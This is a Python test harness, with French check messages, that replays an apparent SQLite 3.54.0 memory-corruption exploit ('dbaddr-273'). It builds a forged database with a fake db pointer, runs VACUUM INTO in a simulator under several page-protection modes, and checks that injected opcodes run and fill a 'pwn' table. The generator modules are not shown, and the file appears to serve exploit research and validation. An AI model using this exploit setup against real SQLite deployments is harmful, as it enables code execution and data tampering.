#!/usr/bin/env python3
"""check_lab.py - lab replay for dbaddr-273 (Linux x86_64, SQLite 3.54.0, XZone sim).

Builds the issue4-gen forged database (int2 frame, aVar[0].db = 0x600000000000),
then runs the READONLY VACUUM INTO driver sim_db with the fake page in 5 modes:
  rw    : PROT_READ|PROT_WRITE, zero page            (reference)
  robig : aLimit[LENGTH] (+0x88) = 0x7fffffff, then PROT_READ (bind_blob OK)
  ro    : PROT_READ, zero page (aLimit=0 -> TOOBIG branch, pParse read)
  none  : PROT_NONE  (control: first Mem.db read is [db+0x88] -> SIGSEGV)
  nz    : RW page, qword +0x320 (vanilla pnBytesFreed) != 0 (no crash, no write)

Checks: forged opcodes executed (OP_Integer 72 / OP_ResultRow 85), VACUUM rc=0,
pwn = 3 rows in rw/robig/ro/nz; SIGSEGV at 0x600000000088 in none.
Output: "ok ..." / "FAIL ..."; exit 0 if all pass.
Usage: python3 tools/check_lab.py   (WORK=/tmp/dbaddr-273)
"""
import os
import re
import subprocess
import sys

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
TOOLS = os.path.join(HERE, "tools")
W = os.environ.get("WORK", "/tmp/dbaddr-273")
RUN = os.path.join(W, "run")
LOGS = os.path.join(HERE, "logs")
SIM = os.path.join(W, "sim_db")
CLI = os.path.join(W, "sq354")
FAKE_DB = 0x600000000000
sys.path.insert(0, TOOLS)
import model  # noqa: E402
import gen    # noqa: E402

os.makedirs(LOGS, exist_ok=True)
os.makedirs(RUN, exist_ok=True)
fails = 0


def ok(cond, msg):
    global fails
    print(("ok   " + msg) if cond else ("FAIL " + msg))
    if not cond:
        fails += 1


def filtered(text):
    return "\n".join(ln for ln in text.splitlines() if not ln.startswith("[T4] cb ")) + "\n"


def run_mode(mode, vacdb, outdb, tag):
    env = dict(os.environ, NB_DBG="1", NB_REPORT="1", NB_WATCH="1")
    r = subprocess.run([SIM, mode, "run", vacdb, outdb], text=True,
                       capture_output=True, env=env, timeout=180)
    out = (r.stdout or "") + (r.stderr or "")
    open(os.path.join(LOGS, tag + "_sim.txt"), "w").write(filtered(out))
    return r.returncode, out


def pwn_rows(outdb):
    script = ".dbconfig defensive off\n.dbconfig writable_schema on\nSELECT count(*) FROM pwn;\n"
    r = subprocess.run([CLI, outdb], input=script, text=True, capture_output=True, timeout=30)
    lines = [ln for ln in (r.stdout or "").splitlines() if re.fullmatch(r"\d+", ln)]
    return int(lines[-1]) if lines else -1


def main():
    # 1. model + frame
    d = model.design(fake_db=FAKE_DB, p1_val=2)
    rep = model.report(d, verbose=False)
    S = d["S"]
    ok(rep["ok"] and len(S) == 2024, "modele : S=2024 o, simulation du callback exacte (=S)")
    ok(len(rep["input"]) == 792, "modele : poslist d'entree 792 o <= 1016 (nSpace 1024)")
    T = S[1024 + 864:1024 + 1000]
    mem0 = T[24:80]
    mem1 = T[80:136]
    u0 = int.from_bytes(mem0[0:8], "little")
    flags0 = int.from_bytes(mem0[20:22], "little")
    db0 = int.from_bytes(mem0[24:32], "little")
    sz0 = int.from_bytes(mem0[32:36], "little")
    flags1 = int.from_bytes(mem1[20:22], "little")
    db1 = int.from_bytes(mem1[24:32], "little")
    sz1 = int.from_bytes(mem1[32:36], "little")
    ok(u0 == 1 and flags0 == 4 and db0 == FAKE_DB and sz0 == 0,
       "cadre : aVar[0] = {u.i=1, flags=MEM_Int(4), db=0x600000000000, szMalloc=0}")
    ok(flags1 == 0 and db1 == FAKE_DB and sz1 == 0,
       "cadre : aVar[1] = {flags=0, db=0x600000000000, szMalloc=0}")
    ok(T[0:24] == bytes(24), "cadre : apCsr[0..2]=0 (24 o)")

    # 2. build the forged database once
    db = os.path.join(RUN, "p0.db")
    gen.build(db, CLI, ncol=128, twice=True, verbose=False, fake_db=FAKE_DB)
    vac = db + "_vac.db"
    ok(os.path.exists(vac), "base forgee + base piegee _vac.db construites")

    # 3. modes
    good = {"rw": "PROT_READ|PROT_WRITE", "robig": "PROT_READ (aLimit=0x7fffffff)",
            "ro": "PROT_READ (aLimit=0 -> TOOBIG)", "nz": "RW + pnBytesFreed!=0 (vanilla +0x320)"}
    for mode, desc in good.items():
        tag = "p0_" + mode
        outdb = os.path.join(RUN, "out_%s.db" % tag)
        rc, out = run_mode(mode, vac, outdb, tag)
        nbop = re.findall(r"NBOP n=\d+ aOp=0x[0-9a-f]+ slot=(\d+) op=(\d+) "
                          r"p4t=(-?\d+) p5=(\d+) p1=(-?\d+) p2=(-?\d+) p3=(-?\d+)", out)
        ok(rc == 0 and "SIMSEGV" not in out,
           "%s (%s) : pas de SIGSEGV, sim_db rc=0" % (mode, desc))
        ok("VACUUM main INTO" in out and "rc=0 extended=0" in out,
           "%s : VACUUM main INTO rc=0" % mode)
        ok(len(nbop) >= 2 and nbop[0][1] == "72" and int(nbop[0][4]) == 2
           and int(nbop[0][5]) == 1 and nbop[1][1] == "85",
           "%s : opcodes forges executes slot0=Integer(72,p1=2,p2=1) slot1=ResultRow(85)" % mode)
        rows = pwn_rows(outdb)
        ok(rows == 3, "%s : table pwn de sortie = 3 lignes (attendu)" % mode)
        if mode in ("ro", "robig"):
            ok("NBD2 mode=%s fake_db=0x600000000000 prot=1" % mode in out,
               "%s : la page du faux db est bien en lecture seule (prot=1)" % mode)
        if mode == "nz":
            ok("NBD2 nz_counter=0" in out,
               "nz : compteur intact (aucune ecriture dans le faux db)")

    # 4. PROT_NONE control
    tag = "p0_none"
    rc, out = run_mode("none", vac, os.path.join(RUN, "out_%s.db" % tag), tag)
    segv = [ln for ln in out.splitlines() if ln.startswith("SIMSEGV")]
    ok(rc == 139 and len(segv) == 1,
       "none (PROT_NONE) : SIGSEGV attendu, rc=139")
    ok(len(segv) == 1 and "addr=0x600000000088" in segv[0],
       "none : premier acces au faux db = [db+0x88] (aLimit[0], bind_blob) -> 0x600000000088")

    print("\n%d FAIL" % fails if fails else "\nall lab checks ok")
    return 0 if fails == 0 else 1


if __name__ == "__main__":
    sys.exit(main())
